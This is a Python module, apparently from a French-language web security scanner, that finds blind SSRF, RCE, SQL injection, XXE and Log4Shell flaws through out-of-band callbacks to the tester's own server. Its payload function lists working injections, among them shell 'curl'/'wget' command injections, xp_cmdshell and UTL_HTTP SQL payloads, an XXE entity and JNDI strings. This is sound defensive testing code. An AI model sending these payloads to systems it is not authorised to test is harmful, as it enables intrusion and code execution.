"""OAST/OOB web — détection de vulnérabilités AVEUGLES (#6/6).

Beaucoup de vulns à fort impact ne renvoient rien de visible : SSRF aveugle,
RCE aveugle, SQLi hors-bande, XXE, JNDI/Log4Shell. Le seul signal fiable est un
**callback** vers un serveur qu'on contrôle (catcher ``/oast/<token>`` du
serveur NZOYI, store ``GLOBAL_OAST``).

Ce module étend l'OAST — jusqu'ici réservé aux outils CLI — à la surface web :
pour chaque point injectable, on émet des charges par classe portant l'URL de
callback (token unique), puis on **confirme** via le store. Seul un callback reçu
produit un finding (``verified``) ; sans callback, rien n'est inventé.

Non destructif côté NZOYI (aucune exécution locale) ; les charges ne sont
envoyées que sous périmètre/gates, comme le reste du DAST.
"""

from __future__ import annotations

import asyncio
import hashlib
from dataclasses import dataclass, field
from typing import Any, Awaitable, Callable
from urllib.parse import urlparse

from agents.oast_agent import OASTAgent
from web.model import SiteMap

Sender = Callable[[str, str, str, str, str], "Any | Awaitable[Any]"]

# Classes de vulns aveugles confirmables par callback HTTP.
OOB_CLASSES = ("ssrf", "blind_rce", "blind_sqli", "xxe", "log4shell")

_SEV = {"ssrf": "high", "blind_rce": "critical", "blind_sqli": "high",
        "xxe": "high", "log4shell": "critical"}
_TITLE = {"ssrf": "SSRF aveugle (callback hors-bande confirmé)",
          "blind_rce": "RCE aveugle (callback hors-bande confirmé)",
          "blind_sqli": "SQLi hors-bande (callback confirmé)",
          "xxe": "XXE (entité externe → callback confirmé)",
          "log4shell": "Injection JNDI/Log4Shell (callback confirmé)"}


def _payloads(cls: str, cb: str, host: str, token: str) -> list[str]:
    if cls == "ssrf":
        return [cb, f"http://{host}/oast/{token}"]
    if cls == "blind_rce":
        return [f";curl {cb};", f"$(curl {cb})", f"`wget -qO- {cb}`", f"|curl {cb}"]
    if cls == "blind_sqli":
        return [f"'||(SELECT UTL_HTTP.REQUEST('{cb}') FROM dual)||'",
                f"';DECLARE @q VARCHAR(999);SET @q='{cb}';EXEC xp_cmdshell 'curl '+@q;--"]
    if cls == "xxe":
        return [f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "{cb}">]><r>&x;</r>']
    if cls == "log4shell":
        # La confirmation exige un catcher LDAP/DNS ; le token est porté au cas où.
        return [f"${{jndi:ldap://{host}/oast/{token}}}", f"${{jndi:dns://{host}/{token}}}"]
    return []


@dataclass
class OobFinding:
    category: str
    url: str
    param: str
    evidence: dict[str, Any]


@dataclass
class OobResult:
    probes: int = 0
    findings: list[OobFinding] = field(default_factory=list)

    def to_findings(self) -> list[dict[str, Any]]:
        out = []
        for f in self.findings:
            fid = "web-oob-" + hashlib.sha1(
                f"{f.category}{f.url}{f.param}".encode()).hexdigest()[:12]
            out.append({
                "id": fid, "title": _TITLE.get(f.category, f.category),
                "severity": _SEV.get(f.category, "high"),
                "tool": "web_oob", "matched_at": f.url, "status": "verified",
                "kind": f"oob_{f.category}", "source": "web",
                "detail": f"Callback hors-bande reçu ({f.evidence.get('protocol')}) "
                          f"depuis {f.evidence.get('source_ip')} — vuln aveugle confirmée.",
                "oast_token": f.evidence.get("token"),
                "oast_confirmed": True, "param": f.param,
            })
        return out


class OobScanner:
    def __init__(self, send: Sender, oast: OASTAgent | None = None,
                 classes: tuple[str, ...] = OOB_CLASSES, max_points: int = 40) -> None:
        self.send = send
        self.oast = oast or OASTAgent()
        self.classes = classes
        self.max_points = max_points

    async def _send(self, method, url, param, via, value) -> None:
        res = self.send(method, url, param, via, value)
        if asyncio.iscoroutine(res) or isinstance(res, Awaitable):
            await res

    async def scan(self, sitemap: SiteMap) -> OobResult:
        result = OobResult()
        minted: list[tuple[dict, str, str]] = []  # (point, class, token)

        for pt in sitemap.injectable_points()[:self.max_points]:
            for cls in self.classes:
                token, cb = self.oast.probe({"point": pt, "class": cls})
                host = urlparse(cb).netloc
                minted.append((pt, cls, token))
                for payload in _payloads(cls, cb, host, token):
                    await self._send(pt["method"], pt["url"], pt["param"], pt["via"], payload)
                    result.probes += 1

        # Passe de confirmation : seul un callback reçu produit un finding.
        for pt, cls, token in minted:
            if self.oast.confirm(token):
                ev = self.oast.evidence(token) or {"token": token}
                result.findings.append(OobFinding(
                    category=cls, url=pt["url"], param=pt["param"], evidence=ev))
        return result
